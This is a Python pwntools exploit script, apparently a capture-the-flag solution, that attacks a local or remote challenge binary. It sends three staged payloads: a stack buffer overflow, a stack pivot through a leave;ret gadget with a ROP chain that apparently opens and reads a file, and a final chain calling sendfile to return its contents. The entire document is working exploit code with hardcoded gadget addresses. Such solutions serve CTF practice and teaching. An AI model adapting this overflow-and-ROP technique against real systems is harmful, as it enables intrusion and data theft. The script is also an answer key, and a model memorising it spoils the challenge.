from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./chall_patched"
exe = context.binary = ELF(_path, checksec=False)
libc = ELF("./libc.so.6", checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(_path)

def p(_data, _arch = 64, endian = 'little'):
    return p64(_data, endian)

chall = conn()

def _send(_rgx, _data):
    chall.sendafter(_rgx, _data)

def check():
    chall.interactive()
    exit()

def main():
    _leave_ret = 0x401681
    #Make it rop to read
    _send(b'(max 40): ', b'0x40')
    payload = b'a' * 0x28
    payload += b'\x04\x00\x00\x00'
    payload += b'a' * 4
    exe.address = 0x3fe000
    payload += p(0x404a00) + p(0x4015B8)
    _send(b'send back.', payload)

    #Rop to open then read
    _send(b'(max 40): ', b'0x40')
    new_rbp = 0x4049e8
    payload = p(0x4021F2) + p(new_rbp) + p(0x4012C9)
    payload += p(0x404800)
    payload += p(0x4015B8)
    payload += p(0xffffffffffffffff)
    payload += p(0x4049d8) + p(_leave_ret)
    _send(b'send back.', payload)

    #Rop to sendfile
    _send(b'(max 40): ', b'0x40')
    payload = p(4)
    payload += b'\x01' * (0x30 - len(payload))
    payload += p(0x4047d0 + 0x14) + p(0x40134C)
    _send(b'send back.', payload)
    check()

if __name__ == "__main__":
    main()
